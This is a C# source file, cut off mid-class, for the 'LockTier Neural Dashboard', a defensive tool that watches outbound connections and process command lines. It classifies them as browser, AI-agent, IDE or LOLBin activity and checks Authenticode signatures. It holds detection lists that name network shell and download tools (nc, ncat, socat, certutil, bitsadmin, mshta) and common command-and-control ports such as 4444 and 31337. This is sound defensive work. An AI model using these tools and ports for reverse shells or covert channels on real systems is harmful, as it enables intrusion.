// SPDX-License-Identifier: GPL-3.0-or-later
using System.Collections.Concurrent;
using System.Collections.ObjectModel;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Net;
using System.Runtime.InteropServices;
using System.Text.Json;
using System.Text.RegularExpressions;
using Avalonia.Threading;
using CommunityToolkit.Mvvm.ComponentModel;
using CommunityToolkit.Mvvm.Input;
using LockTier.Contracts;
using LockTier.Contracts.Neural;
using LockTier.Presentation;

namespace LockTier.UI.Avalonia;

public sealed record NeuralFindingRow(
    DateTimeOffset TimestampUtc,
    string EntityId,
    string AppFamily,
    string Family,
    float RiskScore,
    bool HighConfidence,
    IReadOnlyList<string> Concepts,
    string ConceptsSummary,
    string Detail,
    string? FilePath = null,
    bool EdgeVerified = false,
    string? EdgeJudgeVersion = null,
    string? AppPath = null,
    int? ProcessId = null)
{
    public string DateTimeLabel => TimestampUtc.ToLocalTime().ToString("yyyy-MM-dd HH:mm:ss", CultureInfo.InvariantCulture);
    public string SeverityLabel => HighConfidence ? "HIGH CONF" : "ADVISORY";
    public string ScoreText => $"{Math.Round(RiskScore * 100.0):0}%";
    public string ScoreBadge => EdgeVerified
        ? $"{ScoreText} · {SeverityLabel} · EDGE"
        : $"{ScoreText} · {SeverityLabel}";
    public string VerificationSourceText => EdgeVerified
        ? $"Hybrid Edge Neural Judge ({EdgeJudgeVersion ?? "guard.opendkg.org"} · zero-PII embeddings)"
        : "Local Stage-1 CPU ONNX (100% on-device)";
    public bool IsAdvisory => !HighConfidence;
    public bool HasFilePath => !string.IsNullOrWhiteSpace(FilePath);
    public bool HasAppPath => !string.IsNullOrWhiteSpace(AppPath);
    public string FolderPath => ResolveFolderPath(AppPath ?? FilePath);
    public string ProcessContextText => HasAppPath
        ? (ProcessId is > 0 ? $"{AppPath} (PID {ProcessId})" : AppPath!)
        : (ProcessId is > 0 ? $"PID {ProcessId} (path unavailable)" : "—");

    private static string ResolveFolderPath(string? path)
    {
        if (string.IsNullOrWhiteSpace(path))
        {
            return "—";
        }

        var trimmed = path.Trim().TrimEnd('\\', '/');
        var lastSep = trimmed.LastIndexOfAny(['\\', '/']);
        if (lastSep > 0)
        {
            return trimmed[..lastSep];
        }

        return trimmed.Length > 0 ? trimmed : "—";
    }
}

public sealed record NeuralScoredEventRow(
    DateTimeOffset TimestampUtc,
    string EntityId,
    string SurfaceLabel,
    string AppFamily,
    string VerdictLabel,
    bool IsClear,
    bool IsAdvisory,
    bool HighConfidence,
    float RiskScore,
    float LatencyMs,
    string Detail)
{
    public string TimeLabel => TimestampUtc.ToLocalTime().ToString("HH:mm:ss", CultureInfo.InvariantCulture);
    public string DateTimeLabel => TimestampUtc.ToLocalTime().ToString("yyyy-MM-dd HH:mm:ss", CultureInfo.InvariantCulture);
    public string ScoreText => $"{Math.Round(RiskScore * 100.0):0.0}%";
    public string LatencyText => LatencyMs > 0f ? $"{LatencyMs:0.0} ms" : "< 1 ms";
    public string VerdictBadge => $"{ScoreText} · {VerdictLabel}";
}

public sealed record NeuralTrackedEntityRow(
    string EntityId,
    string AppFamily,
    int EventsCount,
    string LastSurfaceLabel,
    float MaxRiskScore,
    bool HasAlert,
    DateTimeOffset LastSeenUtc,
    string? AppPath = null)
{
    public string LastSeenLabel => LastSeenUtc.ToLocalTime().ToString("HH:mm:ss", CultureInfo.InvariantCulture);
    public string LastSeenDateTimeLabel => LastSeenUtc.ToLocalTime().ToString("yyyy-MM-dd HH:mm:ss", CultureInfo.InvariantCulture);
    public string EventsCountText => $"{EventsCount:N0} event{(EventsCount == 1 ? string.Empty : "s")}";
    public string MaxScoreText => $"{Math.Round(MaxRiskScore * 100.0):0.0}%";
    public string StatusLabel => HasAlert ? "ALERTED" : "CLEAR";
    public string StatusBadge => $"{MaxScoreText} · {StatusLabel}";
    public bool IsClear => !HasAlert;
    public bool HasAppPath => !string.IsNullOrWhiteSpace(AppPath);
    public string FolderPath => ResolveFolderPath(AppPath);
    public string SubtitleSummaryText => HasAppPath
        ? $"{LastSurfaceLabel} · {FolderPath}"
        : $"Last surface: {LastSurfaceLabel}";

    private static string ResolveFolderPath(string? appPath)
    {
        if (string.IsNullOrWhiteSpace(appPath))
        {
            return "—";
        }

        var trimmed = appPath.Trim().TrimEnd('\\', '/');
        var lastSep = trimmed.LastIndexOfAny(['\\', '/']);
        if (lastSep > 0)
        {
            return trimmed[..lastSep];
        }

        return trimmed.Length > 0 ? trimmed : "—";
    }
}

/// <summary>
/// Dedicated LockTier Neural Dashboard:
/// real-time local CPU behavioral AI engine (<c>locktier-neurald</c>), ECDSA P-256 signed model
/// updates from <c>guard.opendkg.org</c>, live detections + inspector, and local benign allowlist.
/// Enterprise builds attach MDM governance and OCSF v1.1 SIEM formatting via <see cref="EnterpriseOcsfFormatter"/>.
/// </summary>
public sealed partial class LockTierNeuralDashboardPageViewModel : PageViewModel, IDisposable
{
    private readonly IUserInteraction _ui;
    private readonly NeuralGuardSettingsStore _settingsStore = new();
    private readonly LocalQuarantineStore _quarantine = new();
    private readonly NeuralGuardClient _client;
    private static readonly JsonSerializerOptions IndentedJson = new() { WriteIndented = true };
    private static readonly Regex LocalFilePathRx = new(
        @"(?<path>(?:[A-Za-z]:\\[^\r\n""'<>|]+?\.(?:exe|dll|ps1|bat|cmd|vbs|js|msi|scr|sh|py))|(?:/(?:Users|home|tmp|var/tmp)/[^\s""'<>|]+?\.(?:sh|py|bin|elf|app|dmg|pkg)))",
        RegexOptions.Compiled | RegexOptions.IgnoreCase,
        TimeSpan.FromMilliseconds(100));
    private bool _initializing;
    private bool _disposed;
    private string _activeModelVersion = "1.1.0";
    private Func<NeuralFindingRow, string, string>? _enterpriseOcsfFormatter;
    private Func<bool>? _enterpriseOcsfLicenseCheck;
    private static readonly System.Net.Http.HttpClient SiemWebhookHttp = new(new System.Net.Http.SocketsHttpHandler
    {
        AllowAutoRedirect = false,
        UseProxy = false,
        ConnectTimeout = TimeSpan.FromSeconds(3),
        PooledConnectionLifetime = TimeSpan.FromMinutes(2),
    }, disposeHandler: true)
    {
        Timeout = TimeSpan.FromSeconds(5),
    };
    private readonly Dictionary<string, DateTimeOffset> _observedFlows = new(StringComparer.OrdinalIgnoreCase);
    private readonly Dictionary<string, DateTimeOffset> _recentFindingDedupe = new(StringComparer.OrdinalIgnoreCase);
    private readonly Dictionary<string, NeuralTrackedEntityRow> _trackedEntityMap = new(StringComparer.OrdinalIgnoreCase);
    // Strictly UI-local app-path & PID map for Findings and Tracked Entities display (never sent to neurald or cloud).
    private readonly ConcurrentDictionary<string, string> _entityAppPaths = new(StringComparer.OrdinalIgnoreCase);
    private readonly ConcurrentDictionary<string, int> _entityProcessIds = new(StringComparer.OrdinalIgnoreCase);
    private static readonly ConcurrentDictionary<string, bool> AuthenticodeCache = new(StringComparer.OrdinalIgnoreCase);
    internal static Func<string, bool>? SignatureVerifierForTests { get; set; }
    private readonly ConcurrentQueue<(NormalizedBehaviorEvent Ev, NeuralScoreResult Score, DateTimeOffset NowUtc)> _pendingScoredEvents = new();
    private int _scoredFlushScheduled;
    private const int MaxRecentScoredEvents = 100;
    private const int MaxTrackedEntitiesDisplayed = 64;
    private DateTimeOffset _lastLiveHealthRefreshUtc = DateTimeOffset.MinValue;
    private DateTimeOffset _lastFindingHealthRefreshUtc = DateTimeOffset.MinValue;

    private static readonly HashSet<string> BrowserProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        "chrome", "msedge", "firefox", "brave", "opera", "vivaldi", "safari", "arc",
        "waterfox", "librewolf", "thorium", "chromium", "msedgewebview2", "webview2", "guardian",
    };

    private static readonly HashSet<string> AiAgentProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        "openchamber", "opencode", "claude", "codex", "copilot", "gemini", "cline", "zcode",
        "hermes", "openclaw", "ollama", "lmstudio", "antigravity", "language_server_windows_x64",
    };

    private static readonly HashSet<string> IdeAndDevProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        "code", "cursor", "windsurf", "rider", "devenv", "idea64", "pycharm64", "webstorm64",
        "goland64", "clion64", "dotnet", "node", "python", "python3", "py", "git", "git-remote-https",
        "cargo", "rustc", "go", "java", "javaw", "docker", "com.docker.backend", "podman", "wsl",
        "ssh", "gh", "npm", "pnpm", "bun", "uv", "pip", "conda", "clang", "msbuild", "warp",
    };

    private static readonly HashSet<string> LolbinProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        "powershell", "pwsh", "cmd", "wscript", "cscript", "mshta", "rundll32", "regsvr32",
        "certutil", "bitsadmin", "msiexec", "wmic", "schtasks", "curl", "wget", "bash", "sh",
        "zsh", "nc", "ncat", "socat", "pythonw",
    };

    private static readonly HashSet<int> HighRiskC2Ports = [4444, 1337, 31337, 6667, 9001, 9050, 9222];

    public LockTierNeuralDashboardPageViewModel(IUserInteraction ui)
        : base("Neural Dashboard", "Local behavioral AI shield — detects stealth threats privately on your CPU", "\uE950")
    {
        _ui = ui ?? throw new ArgumentNullException(nameof(ui));
        _client = new NeuralGuardClient(_settingsStore);
        _client.FindingRaised += OnFindingRaised;
        _client.EventScored += OnEventScored;
        Initialize();
    }

    public NeuralGuardClient Client => _client;

    /// <summary>
    /// Feeds newly observed outbound network flows from the live OS monitor into LockTier Neural's
    /// bounded background queue (zero disk I/O, 5-minute per-flow deduplication, no-op when OFF).
    /// </summary>
    public void ObserveConnections(IEnumerable<ConnectionRow>? connections)
    {
        if (_disposed || !NeuralEnabled || !_client.IsRunning || connections is null)
        {
            return;
        }

        var now = DateTimeOffset.UtcNow;
        if (_observedFlows.Count >= 512)
        {
            PruneObservedFlows(now);
        }

        var enqueued = 0;
        foreach (var row in connections)
        {
            if (enqueued >= 8)
            {
                break;
            }

            if (row is null)
            {
                continue;
            }

            var rawEndpoint = row.RemoteEndpoint;
            if (string.IsNullOrWhiteSpace(rawEndpoint) || rawEndpoint.Length > 256)
            {
                continue;
            }

            if (!TryParseObservedEndpoint(rawEndpoint, out var host, out var port, out var isLocalOrPrivate))
            {
                continue;
            }

            // Skip Windows kernel unowned / closing TIME_WAIT sockets (PID 0) unless touching a
            // high-risk C2 port — they have no owning process and otherwise flood Tracked Entities
            // with noisy "system · unowned (pid 0)" entries.
            var isKernelUnownedOrTimeWait =
                row.ProcessId <= 0 ||
                string.Equals(row.State, "TimeWait", StringComparison.OrdinalIgnoreCase) ||
                string.Equals(row.State, "TIME_WAIT", StringComparison.OrdinalIgnoreCase);
            if (isKernelUnownedOrTimeWait && !HighRiskC2Ports.Contains(port))
            {
                continue;
            }

            var appName = SanitizeObservedLabel(row.AppDisplayName, 128);
            if (appName.Length == 0)
            {
                appName = "unknown";
            }

            var appPath = row.Source?.AppPath ?? string.Empty;
            var key = $"{appName}|{host}:{port}";
            if (_observedFlows.TryGetValue(key, out var until) && until > now)
            {
                continue;
            }

            _observedFlows[key] = now.AddMinutes(10);
            if (_observedFlows.Count > 512)
            {
                PruneObservedFlows(now);
            }

            var ev = BuildObservedNetworkFlowEvent(appName, appPath, host, port, isLocalOrPrivate);
            if (_entityAppPaths is not null && !string.IsNullOrWhiteSpace(appPath))
            {
                if (_entityAppPaths.Count >= 512)
                {
                    _entityAppPaths.Clear();
                }

                _entityAppPaths[ev.EntityId] = appPath.Trim();
            }

            if (_entityProcessIds is not null && row.ProcessId > 0)
            {
                if (_entityProcessIds.Count >= 512)
                {
                    _entityProcessIds.Clear();
                }

                _entityProcessIds[ev.EntityId] = row.ProcessId;
            }

            if (_client.TryEnqueue(ev))
            {
                enqueued++;
            }
        }

        if (enqueued > 0 && now - _lastLiveHealthRefreshUtc >= TimeSpan.FromSeconds(15))
        {
            _lastLiveHealthRefreshUtc = now;
            _ = RefreshHealthAsync();
        }
    }

    internal static NormalizedBehaviorEvent BuildObservedNetworkFlowEvent(
        string appName,
        string appPath,
        string host,
        int port,
        bool isLocalOrPrivate)
    {
        var normalizedApp = NormalizeProcessFamily(appName);
        var isIpLiteral = IPAddress.TryParse(host, out _);
        var isTempOrDownloads =
            appPath.Contains(@"\Temp\", StringComparison.OrdinalIgnoreCase) ||
            appPath.Contains(@"\Tmp\", StringComparison.OrdinalIgnoreCase) ||
            appPath.Contains(@"\Downloads\", StringComparison.OrdinalIgnoreCase) ||
            appPath.Contains(@"\Users\Public\", StringComparison.OrdinalIgnoreCase) ||
            appPath.Contains("/tmp/", StringComparison.OrdinalIgnoreCase) ||
            appPath.Contains("/var/tmp/", StringComparison.OrdinalIgnoreCase) ||
            appPath.Contains("/Downloads/", StringComparison.OrdinalIgnoreCase);

        var isSystemDir =
            appPath.Contains(@"\Windows\", StringComparison.OrdinalIgnoreCase) ||
            appPath.StartsWith("/System/", StringComparison.OrdinalIgnoreCase) ||
            appPath.StartsWith("/usr/", StringComparison.OrdinalIgnoreCase) ||
            appPath.StartsWith("/bin/", StringComparison.OrdinalIgnoreCase) ||
            appPath.StartsWith("/sbin/", StringComparison.OrdinalIgnoreCase);

        var isLolbin = LolbinProcessNames.Contains(normalizedApp);
        var isHighRiskC2Port = HighRiskC2Ports.Contains(port);
        var hasValidTempSignature = isTempOrDownloads && !isLolbin && HasTrustedAuthenticodeSignature(appPath);

        string parentClass;
        bool isSigned;
        bool userTrusted;
        bool destIsNew;

        if (isTempOrDownloads && !hasValidTempSignature)
        {
            parentClass = "unknown";
            isSigned = false;
            userTrusted = false;
            destIsNew = true;
        }
        else if (isLolbin)
        {
            parentClass = "shell";
            isSigned = true;
            userTrusted = false;
            destIsNew = true;
        }
        else if (BrowserProcessNames.Contains(normalizedApp))
        {
            parentClass = "browser";
            isSigned = true;
            userTrusted = true;
            destIsNew = isHighRiskC2Port;
        }
        else if (AiAgentProcessNames.Contains(normalizedApp))
        {
            parentClass = "ai_agent";
            isSigned = true;
            userTrusted = true;
            destIsNew = isHighRiskC2Port;
        }
        else if (IdeAndDevProcessNames.Contains(normalizedApp))
        {
            parentClass = "ide";
            isSigned = true;
            userTrusted = true;
            destIsNew = isHighRiskC2Port;
        }
        else if (isHighRiskC2Port)
        {
            parentClass = "unknown";
            isSigned = false;
            userTrusted = false;
            destIsNew = true;
        }
        else
        {
            // Regular installed OS, enterprise, comms, gaming, or Authenticode-signed updater applications.
            parentClass = "system";
            isSigned = true;
            userTrusted = true;
            destIsNew = false;
        }

        return new NormalizedBehaviorEvent(
            EntityId: $"net:{normalizedApp}",
            Surface: "network_flow",
            AppFamily: normalizedApp,
            ParentClass: parentClass,
            Text: $"outbound {normalizedApp} -> {host}:{port}",
            IsSignedBinary: isSigned,
            IsSystemDir: isSystemDir,
            IsTempOrDownloads: isTempOrDownloads && !hasValidTempSignature,
            IsLolbin: isLolbin,
            DestIsPublic: !isLocalOrPrivate,
            DestIsNewEndpoint: destIsNew,
            DestPort: port,
            Domain: isIpLiteral ? string.Empty : host,
            UserTrustedApp: userTrusted);
    }

    /// <summary>
    /// Feeds live watched LOLBin / script process command lines from Command Guard into LockTier
    /// Neural's <c>process_spawn</c> surface (non-blocking bounded queue, 10-minute dedupe, no-op when OFF).
    /// </summary>
    public void ObserveProcessSpawn(string processName, int processId, string? appPath, string commandLine)
    {
        if (_disposed || !NeuralEnabled || !_client.IsRunning || string.IsNullOrWhiteSpace(commandLine))
        {
            return;
        }

        var trimmedCmd = commandLine.Trim();
        if (trimmedCmd.Length < 12)
        {
            return;
        }

        var normalizedApp = NormalizeProcessFamily(SanitizeObservedLabel(processName, 128));
        if (normalizedApp.Length == 0)
        {
            normalizedApp = "unknown";
        }

        var now = DateTimeOffset.UtcNow;
        var key = $"proc:{normalizedApp}:{trimmedCmd.GetHashCode(StringComparison.OrdinalIgnoreCase):x8}";
        if (_observedFlows.TryGetValue(key, out var until) && until > now)
        {
            return;
        }

        _observedFlows[key] = now.AddMinutes(10);
        if (_observedFlows.Count > 512)
        {
            PruneObservedFlows(now);
        }

        var ev = BuildObservedProcessSpawnEvent(processName, processId, appPath, trimmedCmd);
        if (_entityAppPaths is not null && !string.IsNullOrWhiteSpace(appPath))
        {
            if (_entityAppPaths.Count >= 512)
            {
                _entityAppPaths.Clear();
            }

            _entityAppPaths[ev.EntityId] = appPath.Trim();
        }

        if (_entityProcessIds is not null && processId > 0)
        {
            if (_entityProcessIds.Count >= 512)
            {
                _entityProcessIds.Clear();
            }

            _entityProcessIds[ev.EntityId] = processId;
        }

        _ = _client.TryEnqueue(ev);
    }

    internal static NormalizedBehaviorEvent BuildObservedProcessSpawnEvent(
        string processName,
        int processId,
        string? appPath,
        string commandLine)
    {
        var normalizedApp = NormalizeProcessFamily(SanitizeObservedLabel(processName, 128));
        if (normalizedApp.Length == 0)
        {
            normalizedApp = "unknown";
        }

        var path = (appPath ?? string.Empty).Trim();
        var isTempOrDownloads =
            path.Contains(@"\Temp\", StringComparison.OrdinalIgnoreCase) ||
            path.Contains(@"\Tmp\", StringComparison.OrdinalIgnoreCase) ||
            path.Contains(@"\Downloads\", StringComparison.OrdinalIgnoreCase) ||
            path.Contains(@"\Users\Public\", StringComparison.OrdinalIgnoreCase) ||
            path.Contains("/tmp/", StringComparison.OrdinalIgnoreCase) ||
            path.Contains("/var/tmp/", StringComparison.OrdinalIgnoreCase) ||
            path.Contains("/Downloads/", StringComparison.OrdinalIgnoreCase);

        var isSystemDir =
            path.Contains(@"\Windows\", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("/System/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("/usr/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("/bin/", StringComparison.OrdinalIgnoreCase) ||
            path.StartsWith("/sbin/", StringComparison.OrdinalIgnoreCase);

        var isLolbin = LolbinProcessNames.Contains(normalizedApp);
        var hasValidTempSignature = isTempOrDownloads && !isLolbin && HasTrustedAuthenticodeSignature(path);
        var isSigned = isSystemDir || !isTempOrDownloads || hasValidTempSignature;
        var snippet = commandLine.Trim();
        if (snippet.Length > 384)
        {
            snippet = snippet[..384];
        }

        return new NormalizedBehaviorEvent(
            EntityId: processId > 0 ? $"proc:{normalizedApp}:{processId}" : $"proc:{normalizedApp}",
            Surface: "process_spawn",
            AppFamily: normalizedApp,
            ParentClass: isLolbin ? "shell" : "system",
            Text: snippet,
            IsSignedBinary: isSigned,
            IsSystemDir: isSystemDir,
            IsTempOrDownloads: isTempOrDownloads && !hasValidTempSignature,
            IsLolbin: isLolbin,
            UserTrustedApp: !isLolbin && isSigned && !isTempOrDownloads);
    }

    internal static bool HasTrustedAuthenticodeSignature(string? filePath)
    {
        if (string.IsNullOrWhiteSpace(filePath))
        {
            return false;
        }

        if (SignatureVerifierForTests is not null)
        {
            return SignatureVerifierForTests(filePath);
        }

        if (!OperatingSystem.IsWindows())
        {
            return false;
        }

        try
        {
            var trimmed = filePath.Trim();
            if (!File.Exists(trimmed))
            {
                return false;
            }

            var info = new FileInfo(trimmed);
            var cacheKey = $"{trimmed}|{info.Length}|{info.LastWriteTimeUtc.Ticks}";
            if (AuthenticodeCache.TryGetValue(cacheKey, out var cached))
            {
                return cached;
            }

            if (AuthenticodeCache.Count >= 512)
            {
                AuthenticodeCache.Clear();
            }

            var verified = VerifyWindowsAuthenticode(trimmed);
            AuthenticodeCache[cacheKey] = verified;
            return verified;
        }
        catch
        {
            return false;
        }
    }

    private static bool VerifyWindowsAuthenticode(string filePath)
    {
        var fileInfo = new WinTrustFileInfo
        {
            cbStruct = (uint)Marshal.SizeOf<WinTrustFileInfo>(),
            pcwszFilePath = Marshal.StringToCoTaskMemUni(filePath),
            hFile = nint.Zero,
            pgKnownSubject = nint.Zero,
        };
        var pFileInfo = Marshal.AllocCoTaskMem(Marshal.SizeOf<WinTrustFileInfo>());
        try
        {
            Marshal.StructureToPtr(fileInfo, pFileInfo, false);
            var data = new WinTrustData
            {
                cbStruct = (uint)Marshal.SizeOf<WinTrustData>(),
                dwUIChoice = 2, // WTD_UI_NONE
                fdwRevocationChecks = 0, // WTD_REVOKE_NONE (fast offline verification)
                dwUnionChoice = 1, // WTD_CHOICE_FILE
                pFile = pFileInfo,
                dwStateAction = 0, // WTD_STATEACTION_IGNORE
                dwProvFlags = 0x00001000, // WTD_CACHE_ONLY_URL_RETRIEVAL
            };
            var action = new Guid("00AAC56B-CD44-11d0-8CC2-00C04FC295EE");
            var status = WinVerifyTrust(nint.Zero, ref action, ref data);
            return status == 0;
        }
        catch
        {
            return false;
        }
        finally
        {
            if (fileInfo.pcwszFilePath != nint.Zero)
            {
                Marshal.FreeCoTaskMem(fileInfo.pcwszFilePath);
            }

            Marshal.FreeCoTaskMem(pFileInfo);
        }
    }

    [DllImport("wintrust.dll", ExactSpelling = true, SetLastError = false, CharSet = CharSet.Unicode)]
    private static extern int WinVerifyTrust(nint hwnd, ref Guid pgActionID, ref WinTrustData pWVTData);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    private struct WinTrustFileInfo
    {
        public uint cbStruct;
        public nint pcwszFilePath;
        public nint hFile;
        public nint pgKnownSubject;
    }

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    private struct WinTrustData
    {
        public uint cbStruct;
        public nint pPolicyCallbackData;
        public nint pSIPClientData;
        public uint dwUIChoice;
        public uint fdwRevocationChecks;
        public uint dwUnionChoice;
        public nint pFile;
        public uint dwStateAction;
        public nint hWVTStateData;
        public nint pwszURLReference;
        public uint dwProvFlags;
        public uint dwUIContext;
        public nint pSignatureSettings;
    }

    private static string NormalizeProcessFamily(string raw)
    {
        var clean = raw.Trim().ToLowerInvariant();
        if (clean.EndsWith(".exe", StringComparison.Ordinal))
        {
            clean = clean[..^4];
        }
        else if (clean.EndsWith(".app", StringComparison.Ordinal))
        {
            clean = clean[..^4];
        }

        return clean.Length == 0 ? "unknown" : clean;
    }

    private static string SanitizeObservedLabel(string? raw, int maxLen)
    {
        if (string.IsNullOrWhiteSpace(raw))
        {
            return string.Empty;
        }

        var sb = new System.Text.StringBuilder(Math.Min(maxLen, raw.Trim().Length));
        foreach (var ch in raw.Trim())
        {
            if (sb.Length >= maxLen)
            {
                break;
            }

            if (!char.IsControl(ch) && ch is not ('\u2028' or '\u2029'))
            {
                sb.Append(ch);
            }
        }

        return sb.ToString().Trim();
    }

    private static bool TryParseObservedEndpoint(string endpoint, out string host, out int port, out bool isLocalOrPrivate)
    {
        host = string.Empty;
        port = 0;
        isLocalOrPrivate = false;
        if (string.IsNullOrWhiteSpace(endpoint) || endpoint.Length > 256)
        {
            return false;
        }

        var ep = endpoint.Trim();
        string hostPart;
        string? portPart = null;
        if (ep[0] == '[')
        {
            var close = ep.IndexOf(']');
            if (close <= 1)
            {
                return false;
            }

            hostPart = ep[1..close];
            if (close + 1 < ep.Length)
            {
                if (ep[close + 1] != ':')
                {
                    return false;
                }

                portPart = ep[(close + 2)..];
            }
        }
        else
        {
            var firstColon = ep.IndexOf(':');
            var lastColon = ep.LastIndexOf(':');
            if (lastColon > 0 && firstColon == lastColon)
            {
                hostPart = ep[..lastColon];
                portPart = ep[(lastColon + 1)..];
            }
            else
            {
                hostPart = ep;
            }
        }

        if (hostPart.Length == 0 || hostPart.Length > 253)
        {
            return false;
        }

        foreach (var ch in hostPart)
        {
            if (char.IsControl(ch) || char.IsWhiteSpace(ch) || ch is '/' or '\\' or '@' or '?' or '#')
            {
                return false;
            }
        }

        if (portPart is not null)
        {
            if (!int.TryParse(portPart, NumberStyles.None, CultureInfo.InvariantCulture, out port) || port is < 0 or > 65535)
            {
                return false;
            }
        }

        host = hostPart.Trim('[', ']').TrimEnd('.');
        if (host.Length == 0)
        {
            return false;
        }

        if (host.Equals("localhost", StringComparison.OrdinalIgnoreCase) ||
            host.EndsWith(".localhost", StringComparison.OrdinalIgnoreCase) ||
            host.EndsWith(".local", StringComparison.OrdinalIgnoreCase))
        {
            return false;
        }

        if (IPAddress.TryParse(host, out var ip))
        {
            if (IPAddress.IsLoopback(ip) || ip.Equals(IPAddress.Any) || ip.Equals(IPAddress.IPv6Any))
            {
                return false;
            }

            if (ip.IsIPv4MappedToIPv6)
            {
                ip = ip.MapToIPv4();
                host = ip.ToString();
            }

            isLocalOrPrivate = IsPrivateOrLocalAddress(ip);
            return true;
        }

        if (!host.Contains('.') || host.Length > 253)
        {
            return false;
        }

        foreach (var ch in host)
        {
            if (!char.IsLetterOrDigit(ch) && ch is not ('-' or '.' or '_'))
            {
                return false;
            }
        }

        return true;
    }

    private static bool IsPrivateOrLocalAddress(IPAddress ip)
    {
        if (ip.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork)
        {
            var b = ip.GetAddressBytes();
            return b[0] == 10 ||
                   (b[0] == 172 && b[1] is >= 16 and <= 31) ||
                   (b[0] == 192 && b[1] == 168) ||
                   (b[0] == 169 && b[1] == 254) ||
                   (b[0] == 100 && b[1] is >= 64 and <= 127) ||
                   b[0] == 0 ||
                   b[0] >= 224;
        }

        if (ip.AddressFamily == System.Net.Sockets.AddressFamily.InterNetworkV6)
        {
            var b = ip.GetAddressBytes();
            return ip.IsIPv6LinkLocal || ip.IsIPv6SiteLocal || ip.IsIPv6Multicast || (b[0] & 0xFE) == 0xFC;
        }

        return false;
    }

    private void PruneObservedFlows(DateTimeOffset now)
    {
        if (_observedFlows.Count == 0)
        {
            return;
        }

        foreach (var key in _observedFlows.Where(kv => kv.Value <= now).Select(kv => kv.Key).Take(128).ToArray())
        {
            _observedFlows.Remove(key);
        }

        while (_observedFlows.Count >= 512)
        {
            string? oldestKey = null;
            var oldestValue = DateTimeOffset.MaxValue;
            foreach (var kv in _observedFlows)
            {
                if (kv.Value < oldestValue)
                {
                    oldestValue = kv.Value;
                    oldestKey = kv.Key;
                }
            }

            if (oldestKey is null)
            {
                break;
            }

            _observedFlows.Remove(oldestKey);
        }
    }

    public Func<NeuralFindingRow, string, string>? EnterpriseOcsfFormatter
    {
        get => _enterpriseOcsfFormatter;
        set
        {
            _enterpriseOcsfFormatter = value;
            OnPropertyChanged(nameof(HasEnterpriseOcsf));
        }
    }

    public Func<bool>? EnterpriseOcsfLicenseCheck
    {
        get => _enterpriseOcsfLicenseCheck;
        set
        {
            _enterpriseOcsfLicenseCheck = value;
            OnPropertyChanged(nameof(HasEnterpriseOcsf));
        }
    }

    public bool HasEnterpriseOcsf =>
        _enterpriseOcsfFormatter is not null &&
        (_enterpriseOcsfLicenseCheck?.Invoke() ?? true);

    internal void NotifyLicenseStateChanged()
    {
        OnPropertyChanged(nameof(HasEnterpriseOcsf));
        OnPropertyChanged(nameof(IsMdmEnforced));
        OnPropertyChanged(nameof(MdmStatusText));
    }

    public ObservableCollection<NeuralFindingRow> Findings { get; } = [];

    public ObservableCollection<NeuralFindingRow> FilteredFindings { get; } = [];

    public ObservableCollection<NeuralScoredEventRow> RecentScoredEvents { get; } = [];

    public ObservableCollection<NeuralTrackedEntityRow> TrackedEntities { get; } = [];

    public ObservableCollection<string> AllowlistedApps { get; } = [];

    public IReadOnlyList<string> Filters { get; } = ["All", "High-Conf", "Advisory"];

    [ObservableProperty]
    private string _activeActivityTab = "Detections";

    [ObservableProperty]
    private NeuralScoredEventRow? _selectedScoredEvent;

    [ObservableProperty]
    private NeuralTrackedEntityRow? _selectedTrackedEntity;

    partial void OnSelectedScoredEventChanged(NeuralScoredEventRow? value)
    {
        OnPropertyChanged(nameof(HasSelectedScoredEvent));
        OnPropertyChanged(nameof(SelectedScoredEventExplanationText));
        HasCopyStatus = false;
    }

    partial void OnSelectedTrackedEntityChanged(NeuralTrackedEntityRow? value)
    {
        OnPropertyChanged(nameof(HasSelectedTrackedEntity));
        OnPropertyChanged(nameof(SelectedTrackedEntityExplanationText));
        HasCopyStatus = false;
    }

    public bool HasSelectedScoredEvent => SelectedScoredEvent is not null;

    public bool HasSelectedTrackedEntity => SelectedTrackedEntity is not null;

    public string SelectedScoredEventExplanationText => SelectedScoredEvent is null
        ? string.Empty
        : SelectedScoredEvent.IsClear
            ? $"LockTier Neural inspected this {SelectedScoredEvent.SurfaceLabel.ToLowerInvariant()} activity from '{SelectedScoredEvent.AppFamily}' locally on your CPU in {SelectedScoredEvent.LatencyText} and confirmed normal, benign behavior. No action needed."
            : SelectedScoredEvent.HighConfidence
                ? $"This {SelectedScoredEvent.SurfaceLabel.ToLowerInvariant()} event crossed LockTier Neural's high-confidence alert threshold ({SelectedScoredEvent.ScoreText}). Review it in the Detections tab or mark '{SelectedScoredEvent.AppFamily}' benign if expected."
                : $"This {SelectedScoredEvent.SurfaceLabel.ToLowerInvariant()} event raised a low-priority advisory review signal ({SelectedScoredEvent.ScoreText}). Nothing was terminated automatically — allowlist '{SelectedScoredEvent.AppFamily}' if this is expected behavior.";

    public string SelectedTrackedEntityExplanationText => SelectedTrackedEntity is null
        ? string.Empty
        : SelectedTrackedEntity.IsClear
            ? $"'{SelectedTrackedEntity.AppFamily}' is tracked in LockTier Neural's bounded local session memory ({SelectedTrackedEntity.EventsCountText} inspected, peak score {SelectedTrackedEntity.MaxScoreText}). All observed activity on {SelectedTrackedEntity.LastSurfaceLabel} has been benign."
            : $"'{SelectedTrackedEntity.AppFamily}' is tracked in local session memory ({SelectedTrackedEntity.EventsCountText} inspected, peak score {SelectedTrackedEntity.MaxScoreText}) and triggered at least one advisory or alert during this session. Inspect details in Detections or allowlist if trusted.";

    partial void OnActiveActivityTabChanged(string value)
    {
        OnPropertyChanged(nameof(IsDetectionsTab));
        OnPropertyChanged(nameof(IsScoredEventsTab));
        OnPropertyChanged(nameof(IsTrackedEntitiesTab));
        OnPropertyChanged(nameof(ActivitySectionTitle));
        OnPropertyChanged(nameof(ActivitySectionSubtitle));
    }

    public bool IsDetectionsTab => string.Equals(ActiveActivityTab, "Detections", StringComparison.Ordinal);

